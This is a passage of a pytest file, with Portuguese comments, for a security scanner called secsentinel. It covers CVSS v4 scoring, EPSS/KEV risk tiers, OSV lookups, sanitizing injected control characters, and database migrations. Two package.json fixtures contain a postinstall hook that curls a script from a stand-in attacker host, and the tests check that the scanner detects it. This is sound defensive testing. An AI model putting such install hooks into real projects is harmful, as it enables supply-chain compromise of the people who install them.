"""Testes unitários e de integração da Onda 5: CVSS v4.0, RiskEngine v2, RT-14e, RT-15 e K8s."""

from __future__ import annotations

import importlib.util
import json
import math
import time
from pathlib import Path
from typing import Any
from uuid import UUID, uuid4

import httpx
import pytest
import sqlalchemy as sa
import yaml
from alembic.migration import MigrationContext
from alembic.operations import Operations

from secsentinel.models.finding import Finding, ScannerCategory, SeverityLevel
from secsentinel.models.scan import Scan, ScanStatus, ScanType
from secsentinel.repositories.scan_repo import ScanRepository
from secsentinel.scanners.base import RawFinding
from secsentinel.scanners.local_scanner import (
    LocalScanResult,
    format_scan_json,
    format_scan_text,
)
from secsentinel.scanners.supply_chain.engine import PinnedPackage, SupplyChainScanner
from secsentinel.scanners.supply_chain.osv_client import (
    calculate_cvss_v3_base_score as osv_cvss_v3,
)
from secsentinel.scanners.supply_chain.osv_client import query_osv_vulnerabilities
from secsentinel.services.cvss import (
    MAX_CVSS_VECTOR_LENGTH,
    calculate_cvss_v3_base_score,
    calculate_cvss_v4_base_score,
    parse_cvss_vector_score,
)
from secsentinel.services.risk_engine import (
    PriorityTier,
    SecurityVerdict,
    calculate_risk_assessment,
)

REPO_ROOT = Path(__file__).resolve().parents[2]


def _make_finding(
    *,
    severity: SeverityLevel = SeverityLevel.MEDIUM,
    cvss_score: float = 5.0,
    category: ScannerCategory = ScannerCategory.SUPPLY_CHAIN,
    title: str = "[TEST-001] Achado sintético",
    epss_score: float | None = None,
    in_cisa_kev: bool = False,
    cvss_vector: str | None = None,
) -> RawFinding:
    return RawFinding(
        category=category,
        severity=severity,
        cvss_score=cvss_score,
        title=title,
        description="Descrição sintética para teste.",
        remediation="Remediação sintética.",
        file_path="app.py",
        line_number=1,
        cwe_id="CWE-1395",
        owasp_category="A03:2025",
        epss_score=epss_score,
        in_cisa_kev=in_cisa_kev,
        cvss_vector=cvss_vector,
    )


def _load_migration_module(filename: str) -> Any:
    path = REPO_ROOT / "alembic" / "versions" / filename
    spec = importlib.util.spec_from_file_location("migration_under_test", path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_cvss_v3_shared_module_and_osv_reexport() -> None:
    """Garante reexportação sem duplicação e cálculo exato CVSS v3.0/v3.1."""
    assert osv_cvss_v3 is calculate_cvss_v3_base_score

    vec_crit = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
    vec_scope = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"
    vec_v30 = "CVSS:3.0/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    vec_zero = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N"
    vec_temporal_env = vec_crit + "/E:U/RL:O/RC:C/CR:H/MAV:N/MS:U/MC:H"

    assert calculate_cvss_v3_base_score(vec_crit) == 9.8
    assert calculate_cvss_v3_base_score(vec_scope) == 10.0
    assert calculate_cvss_v3_base_score(vec_v30) == 4.3
    assert calculate_cvss_v3_base_score(vec_zero) == 0.0
    assert calculate_cvss_v3_base_score(vec_temporal_env) == 9.8
    assert parse_cvss_vector_score(vec_crit) == 9.8
    assert parse_cvss_vector_score(vec_v30) == 4.3
    # Duplicata, trailing slash, caracteres de controle e tamanho excessivo são rejeitados.
    assert calculate_cvss_v3_base_score(vec_crit + "/AV:L") is None
    assert calculate_cvss_v3_base_score(vec_crit + "/") is None
    assert calculate_cvss_v3_base_score(vec_crit + "/BAD_KEY:H") is None
    assert calculate_cvss_v3_base_score(vec_crit + "\r\n") is None
    assert calculate_cvss_v3_base_score(" " * 500 + vec_crit) is None
    assert calculate_cvss_v3_base_score("CVSS:3.1/" + ("A:H/" * 200)) is None


def test_cvss_v4_canonical_optional_and_malformed_vectors() -> None:
    """Valida os 8 vetores oficiais FIRST.org, opcionais e rejeição fail-closed em CVSS v4.0."""
    official_cases = [
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H", 10.0),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N", 9.3),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:L", 8.7),
        ("CVSS:4.0/AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N", 8.5),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N", 7.1),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N", 6.9),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:N/VI:L/VA:N/SC:N/SI:N/SA:N", 5.3),
        ("CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:N/SC:N/SI:N/SA:N", 0.0),
    ]
    for vector, expected in official_cases:
        assert calculate_cvss_v4_base_score(vector) == expected, vector
        assert parse_cvss_vector_score(vector) == expected, vector

    vec_93 = "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N"
    vec_low = "CVSS:4.0/AV:L/AC:H/AT:P/PR:H/UI:A/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N"
    vec_opt = vec_93 + "/E:A/CR:H/IR:M/AR:L/MAV:N/MSI:S/S:N/AU:Y"

    low_score = calculate_cvss_v4_base_score(vec_low)
    assert low_score is not None and 0.1 <= low_score <= 2.5
    assert calculate_cvss_v4_base_score(vec_opt) == 9.3
    assert parse_cvss_vector_score(None) is None
    assert parse_cvss_vector_score("INVALID/VECTOR") is None

    # Rejeições obrigatórias: prefixo errado, métrica faltante, valor inválido,
    # chave duplicada, barra final, token malformado, ANSI/NUL/CRLF/bidi e len > MAX pré-strip.
    malformed = [
        "CVSS:3.1/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N",
        "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N",  # falta SA
        "CVSS:4.0/AV:X/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N",  # AV inválido
        "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N/AV:L",  # duplicata
        vec_93 + "/",  # segmento vazio
        vec_93 + "//E:A",  # segmento vazio interno
        vec_93 + "/E:A:B",  # token malformado
        vec_93 + "/bad_key:H",  # chave inválida
        vec_93 + "\r\n",
        "\r\n" + vec_93,
        vec_93 + "\x1b[31m",
        vec_93 + "\x00",
        vec_93 + "\u202e",
        (" " * 500) + vec_93,
        "CVSS:4.0/" + ("E:A/" * ((MAX_CVSS_VECTOR_LENGTH // 3) + 5)),
    ]
    for bad in malformed:
        assert calculate_cvss_v4_base_score(bad) is None, repr(bad)
        assert parse_cvss_vector_score(bad) is None, repr(bad)


@pytest.mark.asyncio
async def test_osv_client_scores_cvss_v4_and_sets_cvss_vector() -> None:
    """Confirma CVSS_V4, gating de `severity[].type`, rejeição de CRLF/ANSI/bidi e vuln_id."""
    from secsentinel.scanners.supply_chain.osv_client import _VULN_ID_RE, _enrich_vuln_details

    vec_v4 = "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N"

    # RT-O5-10: _VULN_ID_RE rejeita traversal, prefixo inválido e > 128 chars.
    for bad_id in (".", "..", "...", "-GHSA-1", ".foo", "a" * 129, "GHSA/../foo", "A..B"):
        assert _VULN_ID_RE.fullmatch(bad_id) is None or ".." in bad_id, bad_id

    seen_get_paths: list[str] = []

    def handler(request: httpx.Request) -> httpx.Response:
        if request.method == "POST":
            return httpx.Response(
                200,
                json={
                    "results": [
                        {
                            "vulns": [
                                {"id": "GHSA-v400-test"},
                                {"id": "GHSA-bad-type"},
                                {"id": "GHSA-dirty-vec"},
                            ]
                        }
                    ]
                },
            )
        vid = request.url.path.rsplit("/", 1)[-1]
        seen_get_paths.append(vid)
        if vid == "GHSA-v400-test":
            return httpx.Response(
                200,
                json={
                    "id": vid,
                    "summary": "Vetor CVSS 4.0",
                    "severity": [{"type": "CVSS_V4", "score": vec_v4}],
                },
            )
        if vid == "GHSA-bad-type":
            return httpx.Response(
                200,
                json={
                    "id": vid,
                    "summary": "Tipo não-CVSS ignorado",
                    "severity": [{"type": "OTHER", "score": "9.9"}],
                },
            )
        return httpx.Response(
            200,
            json={
                "id": vid,
                "summary": "Vetor com CRLF/ANSI/bidi rejeitado",
                "severity": [
                    {"type": "CVSS_V4", "score": vec_v4 + "\r\n"},
                    {"type": "CVSS_V4", "score": vec_v4 + "\x1b[31m"},
                    {"type": "CVSS_V4", "score": vec_v4 + "\u202e"},
                ],
            },
        )

    pkgs = [PinnedPackage("PyPI", "demo-pkg", "1.0.0", "requirements.txt", 1)]
    findings = await query_osv_vulnerabilities(pkgs, transport=httpx.MockTransport(handler))
    by_id = {f.title.split("(")[-1].rstrip(")"): f for f in findings}

    assert by_id["GHSA-v400-test"].cvss_score == 9.3
    assert by_id["GHSA-v400-test"].severity == SeverityLevel.CRITICAL
    assert by_id["GHSA-v400-test"].cvss_vector == vec_v4
    # Tipo OTHER ignorado -> fallback conservador HIGH / 7.5 sem cvss_vector.
    assert by_id["GHSA-bad-type"].cvss_score == 7.5
    assert by_id["GHSA-bad-type"].cvss_vector is None
    # Vetores com CRLF/ANSI/bidi rejeitados -> fallback HIGH / 7.5 sem cvss_vector.
    assert by_id["GHSA-dirty-vec"].cvss_score == 7.5
    assert by_id["GHSA-dirty-vec"].cvss_vector is None

    # Confirma que _enrich_vuln_details bloqueia IDs com ".." mesmo que passem na regex.
    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
        seen_get_paths.clear()
        await _enrich_vuln_details(
            client,
            [".", "..", "...", "-GHSA-1", ".foo", "a" * 129, "GHSA/../foo", "A..B"],
            max_enrich=10,
        )
        assert seen_get_paths == []


def test_risk_engine_v2_backward_compat_and_threat_tiers() -> None:
    """Valida compatibilidade v1, regras KEV/EPSS e sanitização de EPSS inválido."""
    # Sem KEV/EPSS -> comportamento v1 idêntico e PriorityTier.SCHEDULE.
    base_findings = [
        _make_finding(severity=SeverityLevel.MEDIUM, cvss_score=5.3),
        _make_finding(severity=SeverityLevel.LOW, cvss_score=2.5),
    ]
    base = calculate_risk_assessment(base_findings)
    assert base.risk_score == 5.35
    assert base.verdict == SecurityVerdict.WARN
    assert base.kev_findings_count == 0
    assert base.max_epss_score is None
    assert base.priority_tier == PriorityTier.SCHEDULE

    # KEV em achado LOW -> força BLOCK, score >= 9.0 e IMMEDIATE_KEV.
    kev_res = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.LOW, cvss_score=3.0, in_cisa_kev=True)]
    )
    assert kev_res.verdict == SecurityVerdict.BLOCK
    assert kev_res.risk_score == 9.0
    assert kev_res.kev_findings_count == 1
    assert kev_res.priority_tier == PriorityTier.IMMEDIATE_KEV

    # EPSS >= 0.5 com HIGH/CRITICAL ou >= 7.0 -> +0.50 (cap 10.0), BLOCK e FIX_FIRST.
    epss_high = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.HIGH, cvss_score=7.2, epss_score=0.75)]
    )
    assert epss_high.risk_score == 7.7
    assert epss_high.verdict == SecurityVerdict.BLOCK
    assert epss_high.max_epss_score == 0.75
    assert epss_high.priority_tier == PriorityTier.FIX_FIRST

    epss_cap = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.CRITICAL, cvss_score=9.8, epss_score=0.9)]
    )
    assert epss_cap.risk_score == 10.0
    assert epss_cap.priority_tier == PriorityTier.FIX_FIRST

    # EPSS >= 0.5 com LOW (< 7.0) -> +0.50, sobe de PASS para WARN e FIX_NEXT.
    epss_low_sev = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.LOW, cvss_score=3.0, epss_score=0.5)]
    )
    assert epss_low_sev.risk_score == 3.5
    assert epss_low_sev.verdict == SecurityVerdict.WARN
    assert epss_low_sev.priority_tier == PriorityTier.FIX_NEXT

    # EPSS < 0.1 com CVSS >= 7.0 -> MONITOR mantendo score/veredito.
    monitor_res = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.HIGH, cvss_score=7.5, epss_score=0.05)]
    )
    assert monitor_res.risk_score == 7.5
    assert monitor_res.verdict == SecurityVerdict.BLOCK
    assert monitor_res.priority_tier == PriorityTier.MONITOR

    # EPSS inválido (NaN, Inf, -Inf, < 0, > 1, bool) é ignorado sem quebrar o cálculo.
    invalid_values: list[Any] = [
        math.nan,
        math.inf,
        -math.inf,
        -0.1,
        1.5,
        True,
        False,
        "0.9",
    ]
    dirty_findings = [
        _make_finding(severity=SeverityLevel.MEDIUM, cvss_score=5.0, epss_score=val)
        for val in invalid_values
    ]
    dirty_res = calculate_risk_assessment(dirty_findings)
    assert dirty_res.max_epss_score is None
    assert dirty_res.priority_tier == PriorityTier.SCHEDULE
    assert dirty_res.verdict == SecurityVerdict.WARN

    # RT-O5-07: MEDIUM 6.6 + EPSS 0.8 -> pós-boost 7.1 -> FIX_FIRST + BLOCK.
    boosted_res = calculate_risk_assessment(
        [_make_finding(severity=SeverityLevel.MEDIUM, cvss_score=6.6, epss_score=0.8)]
    )
    assert boosted_res.risk_score == 7.1
    assert boosted_res.verdict == SecurityVerdict.BLOCK
    assert boosted_res.priority_tier == PriorityTier.FIX_FIRST

    # RT-O5-07: CRITICAL sem EPSS + HIGH com EPSS 0.05 NÃO pode virar MONITOR.
    mixed_res = calculate_risk_assessment(
        [
            _make_finding(severity=SeverityLevel.CRITICAL, cvss_score=9.5, epss_score=None),
            _make_finding(severity=SeverityLevel.HIGH, cvss_score=7.5, epss_score=0.05),
        ]
    )
    assert mixed_res.priority_tier == PriorityTier.SCHEDULE
    assert mixed_res.verdict == SecurityVerdict.BLOCK

    # Quando TODOS os achados HIGH/CRITICAL têm EPSS < 0.1 -> MONITOR.
    all_low_res = calculate_risk_assessment(
        [
            _make_finding(severity=SeverityLevel.CRITICAL, cvss_score=9.5, epss_score=0.02),
            _make_finding(severity=SeverityLevel.HIGH, cvss_score=7.5, epss_score=0.05),
        ]
    )
    assert all_low_res.priority_tier == PriorityTier.MONITOR
    assert all_low_res.verdict == SecurityVerdict.BLOCK

    # RT-O5-08: CVSS inválido (NaN, inf, -inf, bool, -2.0, 15.0) é sanitizado para [0, 10].
    bad_cvss_cases: list[Any] = [math.nan, math.inf, -math.inf, True, -2.0, 15.0]
    for bad_cvss in bad_cvss_cases:
        res_bad = calculate_risk_assessment(
            [_make_finding(severity=SeverityLevel.LOW, cvss_score=bad_cvss)]
        )
        assert math.isfinite(res_bad.risk_score)
        assert 0.0 <= res_bad.risk_score <= 10.0
    assert (
        calculate_risk_assessment(
            [_make_finding(severity=SeverityLevel.LOW, cvss_score=15.0)]
        ).risk_score
        == 10.0
    )
    assert (
        calculate_risk_assessment(
            [_make_finding(severity=SeverityLevel.LOW, cvss_score=-2.0)]
        ).risk_score
        == 0.0
    )


def test_supply_chain_marks_confirmed_cisa_kev_advisories() -> None:
    """Confirma in_cisa_kev=True apenas nos advisories CISA KEV confirmados."""
    scanner = SupplyChainScanner()
    pkg_json = json.dumps(
        {
            "dependencies": {
                "react-server-dom-webpack": "19.1.0",
                "next": "15.1.0",
                "pgserve": "1.0.0",
            }
        },
        indent=2,
    )
    npm_findings = [
        f for f in scanner.scan_file(pkg_json, "package.json") if "SCA-COMP-001" in f.title
    ]
    assert len(npm_findings) == 3
    by_cve = {f.title.split("(")[-1].rstrip(")"): f for f in npm_findings}
    assert by_cve["CVE-2025-55182"].in_cisa_kev is True
    assert by_cve["CVE-2025-66478"].in_cisa_kev is True
    assert by_cve["CanisterSprawl-2026"].in_cisa_kev is False

    reqs = "langflow==1.3.0\nlitellm==1.80.0\n"
    py_findings = [
        f for f in scanner.scan_file(reqs, "requirements.txt") if "SCA-COMP-001" in f.title
    ]
    py_by_cve = {f.title.split("(")[-1].rstrip(")"): f for f in py_findings}
    assert py_by_cve["CVE-2026-9202"].in_cisa_kev is True
    assert py_by_cve["CVE-2026-59821/59822"].in_cisa_kev is False


def test_local_scanner_formats_expose_threat_intel_fields() -> None:
    """Garante saída JSON e texto com prioridade, KEV, EPSS e cvss_vector."""
    vec_v4 = "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N"
    finding = _make_finding(
        severity=SeverityLevel.CRITICAL,
        cvss_score=9.3,
        title="[SCA-COMP-001] Pacote crítico",
        epss_score=0.84,
        in_cisa_kev=True,
        cvss_vector=vec_v4,
    )
    res = LocalScanResult(
        target="repo",
        files_scanned=1,
        assessment=calculate_risk_assessment([finding]),
        findings=[finding],
    )

    payload = json.loads(format_scan_json(res))
    assert payload["kev_findings_count"] == 1
    assert payload["max_epss_score"] == 0.84
    assert payload["priority_tier"] == "immediate_kev"
    assert payload["findings"][0]["in_cisa_kev"] is True
    assert payload["findings"][0]["epss_score"] == 0.84
    assert payload["findings"][0]["cvss_vector"] == vec_v4

    text = format_scan_text(res)
    assert "Prioridade         : immediate_kev" in text
    assert "[CISA KEV]" in text
    assert "EPSS: 0.84" in text

    # RT-O5-03 / RT-O5-08: JSON estrito (allow_nan=False), cvss_vector sanitizado e KEV estrito.
    dirty_finding = _make_finding(
        severity=SeverityLevel.MEDIUM,
        cvss_score=math.nan,
        epss_score=math.inf,
        in_cisa_kev="false",  # type: ignore[arg-type]
        cvss_vector="CVSS:4.0/BAD\x1b[31m\r\n\u202e",
    )
    dirty_res = LocalScanResult(
        target="repo",
        files_scanned=1,
        assessment=calculate_risk_assessment([dirty_finding]),
        findings=[dirty_finding],
    )
    dirty_json_str = format_scan_json(dirty_res)
    dirty_payload = json.loads(dirty_json_str)
    assert dirty_payload["findings"][0]["cvss_score"] == 0.0
    assert dirty_payload["findings"][0]["epss_score"] is None
    assert dirty_payload["findings"][0]["in_cisa_kev"] is False
    clean_vec = dirty_payload["findings"][0]["cvss_vector"]
    for bad_ch in ("\x1b", "\r", "\n", "\u202e"):
        assert bad_ch not in clean_vec

    truthy_int_finding = _make_finding(
        severity=SeverityLevel.LOW,
        cvss_score=2.0,
        in_cisa_kev=1,  # type: ignore[arg-type]
    )
    truthy_text = format_scan_text(
        LocalScanResult(
            target="repo",
            files_scanned=1,
            assessment=calculate_risk_assessment([truthy_int_finding]),
            findings=[truthy_int_finding],
        )
    )
    assert "[CISA KEV]" not in truthy_text


def test_rt14e_large_manifests_linear_line_lookup() -> None:
    """RT-14e: manifestos de ~512 KB escaneiam em < 3.0s preservando line_number exato."""
    scanner = SupplyChainScanner()

    # package.json ~512 KB com milhares de dependências reais.
    deps_dict: dict[str, str] = {"next": "15.1.0"}
    filler_idx = 0
    while True:
        deps_dict[f"safe-pkg-{filler_idx:05d}"] = "1.2.3"
        filler_idx += 1
        if filler_idx % 500 == 0:
            candidate = json.dumps({"dependencies": deps_dict}, indent=2)
            if len(candidate) >= 480_000:
                break
    deps_dict["bad-unpinned"] = "latest"
    big_pkg_json = json.dumps(
        {"dependencies": deps_dict, "scripts": {"postinstall": "curl https://evil.example/a.sh"}},
        indent=2,
    )
    assert 450_000 <= len(big_pkg_json) <= 550_000

    t0 = time.perf_counter()
    pkg_findings = scanner.scan_file(big_pkg_json, "package.json")
    elapsed_pkg = time.perf_counter() - t0
    # Limite < 3.0s tolera jitter de CI + coverage.py, mas ainda pega O(D*L) (>20s).
    assert elapsed_pkg < 3.0, f"package.json demorou {elapsed_pkg:.3f}s"

    pkg_lines = big_pkg_json.splitlines()
    next_line = next(i for i, ln in enumerate(pkg_lines, 1) if '"next":' in ln)
    bad_line = next(i for i, ln in enumerate(pkg_lines, 1) if '"bad-unpinned":' in ln)
    hook_line = next(i for i, ln in enumerate(pkg_lines, 1) if '"postinstall":' in ln)

    by_title = {f.title.split("]")[0]: f for f in pkg_findings}
    assert by_title["[SCA-COMP-001"].line_number == next_line
    assert by_title["[SCA-DEP-001"].line_number == bad_line
    assert by_title["[SCA-NPM-001"].line_number == hook_line

    # pyproject.toml ~512 KB com milhares de dependências PEP 621.
    toml_lines = ['[project]', 'name = "big"', 'version = "0.1.0"', 'dependencies = [']
    toml_lines.append('    "langflow==1.3.0",')
    cur_len = sum(len(ln) + 1 for ln in toml_lines)
    idx = 0
    while cur_len < 480_000:
        entry = f'    "safe-py-pkg-{idx:05d}>=1.0.0",'
        toml_lines.append(entry)
        cur_len += len(entry) + 1
        idx += 1
    toml_lines.append('    "unpinned-lib",')
    toml_lines.append("]")
    big_pyproject = "\n".join(toml_lines) + "\n"
    assert len(big_pyproject) >= 480_000

    t1 = time.perf_counter()
    py_findings = scanner.scan_file(big_pyproject, "pyproject.toml")
    elapsed_py = time.perf_counter() - t1
    # Limite < 3.0s tolera jitter de CI + coverage.py, mas ainda pega O(D*L) (>20s).
    assert elapsed_py < 3.0, f"pyproject.toml demorou {elapsed_py:.3f}s"

    py_by_title = {f.title.split("]")[0]: f for f in py_findings}
    assert py_by_title["[SCA-COMP-001"].line_number == 5
    expected_unpinned = len(toml_lines) - 1
    assert py_by_title["[SCA-DEP-001"].line_number == expected_unpinned


@pytest.mark.asyncio
async def test_rt15_scan_repo_strips_nul_bytes() -> None:
    """RT-15: remove bytes \\x00 de todos os campos string e error_message persistidos."""
    added_models: list[object] = []

    class FakeSession:
        def add(self, obj: object) -> None:
            added_models.append(obj)

        async def commit(self) -> None:
            return None

        async def refresh(self, _obj: object) -> None:
            return None

    repo = ScanRepository(session=FakeSession())  # type: ignore[arg-type]
    scan = Scan(
        id=uuid4(),
        target="https://api.example.com",
        scan_type=ScanType.API_AUDIT,
        status=ScanStatus.RUNNING,
        triggered_by_id=uuid4(),
        risk_score=0.0,
    )

    async def fake_get_by_id(_scan_id: UUID) -> Scan | None:
        return scan

    repo.get_by_id = fake_get_by_id  # type: ignore[method-assign]

    dirty = RawFinding(
        category=ScannerCategory.DAST,
        severity=SeverityLevel.MEDIUM,
        cvss_score=5.0,
        title="Bad\x00Title" + ("X" * 300),
        description="desc\x00here",
        remediation="fix\x00now",
        file_path="/tmp/a\x00b.py",  # noqa: S108
        cwe_id="CWE-\x0089",
        owasp_category="A05:\x002025",
    )
    await repo.complete_scan_with_findings(scan, [dirty], risk_score=5.0)
    persisted = added_models[0]
    assert isinstance(persisted, Finding)
    assert "\x00" not in persisted.title and len(persisted.title) == 255
    assert persisted.description == "deschere"
    assert persisted.remediation == "fixnow"
    assert persisted.file_path == "/tmp/ab.py"  # noqa: S108
    assert persisted.cwe_id == "CWE-89"
    assert persisted.owasp_category == "A05:2025"

    await repo.mark_failed(scan, "err\x00msg" + ("Y" * 1200))
    assert scan.error_message is not None
    assert "\x00" not in scan.error_message
    assert len(scan.error_message) == 1000

    # RT-O5-06: surrogates UTF-16 viram U+FFFD preservando emoji válido, e create/update_task_id.
    from secsentinel.repositories.scan_repo import _clean_db_text

    cleaned_surr = _clean_db_text("ok\x00\ud800🔒\udfffend")
    assert cleaned_surr == "ok\ufffd🔒\ufffdend"

    created = await repo.create(
        target="https://example.com/\x00\ud800" + ("z" * 2100),
        scan_type=ScanType.API_AUDIT,
        triggered_by_id=uuid4(),
    )
    assert "\x00" not in created.target and "\ud800" not in created.target
    assert len(created.target) == 2048

    await repo.update_task_id(created, "task\x00\udfff" + ("t" * 300))
    assert created.celery_task_id is not None
    assert "\x00" not in created.celery_task_id and "\udfff" not in created.celery_task_id
    assert len(created.celery_task_id) == 255


def test_rt15_migration_d4e8f1a2b3c4_sqlite_upgrade_and_downgrade_guard(tmp_path: Path) -> None:
    """RT-15: valida batch_alter_table SQLite e bloqueio fail-closed em file_path > 1024."""
    migration = _load_migration_module("d4e8f1a2b3c4_widen_finding_file_path.py")
    db_file = tmp_path / "mig_test.db"
    engine = sa.create_engine(f"sqlite:///{db_file}")

    with engine.begin() as conn:
        conn.execute(
            sa.text(
                "CREATE TABLE findings ("
                "id VARCHAR(36) PRIMARY KEY, "
                "file_path VARCHAR(1024) NULL"
                ")"
            )
        )
        conn.execute(
            sa.text("INSERT INTO findings (id, file_path) VALUES ('1', :fp)"),
            {"fp": "a" * 500},
        )

    # Upgrade 1024 -> 2048 em SQLite.
    with engine.begin() as conn:
        ctx = MigrationContext.configure(conn)
        migration.op = Operations(ctx)
        migration.upgrade()
        cols = sa.inspect(conn).get_columns("findings")
        fp_col = next(c for c in cols if c["name"] == "file_path")
        assert fp_col["type"].length == 2048

    # Downgrade permitido quando todas as linhas têm LENGTH(file_path) <= 1024.
    with engine.begin() as conn:
        ctx = MigrationContext.configure(conn)
        migration.op = Operations(ctx)
        migration.downgrade()
        cols = sa.inspect(conn).get_columns("findings")
        fp_col = next(c for c in cols if c["name"] == "file_path")
        assert fp_col["type"].length == 1024

    # Reaplica upgrade, insere registro > 1024 e exige RuntimeError no downgrade.
    with engine.begin() as conn:
        ctx = MigrationContext.configure(conn)
        migration.op = Operations(ctx)
        migration.upgrade()
        conn.execute(
            sa.text("INSERT INTO findings (id, file_path) VALUES ('2', :fp)"),
            {"fp": "b" * 1500},
        )

    with engine.begin() as conn:
        ctx = MigrationContext.configure(conn)
        migration.op = Operations(ctx)
        with pytest.raises(RuntimeError, match="Cannot downgrade"):
            migration.downgrade()

    engine.dispose()


def test_rt_o5_11_migration_d4e8f1a2b3c4_offline_sql_guard() -> None:
    """RT-O5-11: --sql PostgreSQL emite bloco DO $$ sem ';;'; SQLite não emite."""
    from io import StringIO

    migration = _load_migration_module("d4e8f1a2b3c4_widen_finding_file_path.py")

    pg_buf = StringIO()
    pg_ctx = MigrationContext.configure(
        dialect_name="postgresql",
        opts={"as_sql": True, "output_buffer": pg_buf},
    )
    with pg_ctx.begin_transaction():
        migration.op = Operations(pg_ctx)
        migration.downgrade()
    pg_sql = pg_buf.getvalue()
    assert "DO $$" in pg_sql
    assert "RAISE EXCEPTION" in pg_sql
    assert ";;" not in pg_sql

    from alembic.util.exc import CommandError

    sq_buf = StringIO()
    sq_ctx = MigrationContext.configure(
        dialect_name="sqlite",
        opts={"as_sql": True, "output_buffer": sq_buf},
    )
    with sq_ctx.begin_transaction():
        migration.op = Operations(sq_ctx)
        # Alembic batch_alter_table(recreate="always") no SQLite requer reflexão live em --sql.
        with pytest.raises(CommandError, match="--sql mode"):
            migration.downgrade()
    assert "DO $$" not in sq_buf.getvalue()


def test_rt_o5_02_and_09_pep508_parens_and_line_indices() -> None:
    """RT-O5-02 / RT-O5-09: parênteses PEP 508, contraditório, TOML multiline e JSON seções."""
    from secsentinel.scanners.supply_chain.engine import (
        _build_json_key_line_index,
        _build_toml_line_index,
    )

    scanner = SupplyChainScanner()

    # Válidos com parênteses legados PEP 508.
    req_ok = (
        "langflow (<1.4.0)\n"
        "langflow (==1.3.0)\n"
        "langflow[extra] (==1.3.0); python_version>='3.11'\n"
    )
    comp_ok = [
        f for f in scanner.scan_file(req_ok, "requirements.txt") if "SCA-COMP-001" in f.title
    ]
    assert len(comp_ok) == 3 and all(f.in_cisa_kev is True for f in comp_ok)

    pins_ok = scanner.extract_pinned_packages(req_ok, "requirements.txt")
    assert [(p.name, p.version) for p in pins_ok] == [
        ("langflow", "1.3.0"),
        ("langflow", "1.3.0"),
    ]

    assert [
        f
        for f in scanner.scan_file("langflow (==1.4.0)\n", "requirements.txt")
        if "SCA-COMP-001" in f.title
    ] == []
    # Intervalo válido contraditório NÃO dispara SCA-COMP-001.
    assert [
        f
        for f in scanner.scan_file("langflow>=1.5.0,<1.4.0\n", "requirements.txt")
        if "SCA-COMP-001" in f.title
    ] == []

    # Malformados -> SCA-DEP-001 + fail-safe SCA-COMP-001 + nenhum pin extraído.
    for bad_req in (
        "langflow ()",
        "langflow (foo)",
        "langflow (==1.3",
        "langflow ((<1.4.0))",
        "langflow (==1.3.0) extra",
    ):
        found = scanner.scan_file(bad_req + "\n", "requirements.txt")
        titles = [f.title.split("]")[0] for f in found]
        assert "[SCA-DEP-001" in titles, bad_req
        assert "[SCA-COMP-001" in titles, bad_req
        assert scanner.extract_pinned_packages(bad_req + "\n", "requirements.txt") == [], bad_req

    # Mesmo comportamento em pyproject.toml.
    py_bad = '[project]\nname="x"\nversion="0.1.0"\ndependencies=["langflow ((<1.4.0))"]\n'
    py_titles = [f.title.split("]")[0] for f in scanner.scan_file(py_bad, "pyproject.toml")]
    assert "[SCA-DEP-001" in py_titles and "[SCA-COMP-001" in py_titles

    # RT-O5-09: TOML ignora conteúdo dentro de strings multiline e não quebra em \u2028/\x85/\f.
    toml_doc = (
        '[project]\n'
        'description = """\n'
        'langflow = "1.0.0"\n'
        '"langflow==1.3.0"\n'
        '"""\n'
        'note = "a\u2028b\x85c\fd"\n'
        'dependencies = ["langflow==1.3.0"]\n'
    )
    quoted_idx, key_idx = _build_toml_line_index(toml_doc)
    assert quoted_idx["langflow==1.3.0"] == 7
    assert "langflow" not in key_idx

    # RT-O5-09: JSON ignora chaves aninhadas fora das seções e evita colisão entre seções.
    pkg_doc = (
        '{\n'
        '  "meta": {"next": "nested"},\n'
        '  "note": "a\u2028b",\n'
        '  "dependencies": {\n'
        '    "next": "15.1.0",\n'
        '    "postinstall": "1.0.0"\n'
        '  },\n'
        '  "scripts": {\n'
        '    "postinstall": "curl https://evil.example/a.sh"\n'
        '  }\n'
        '}\n'
    )
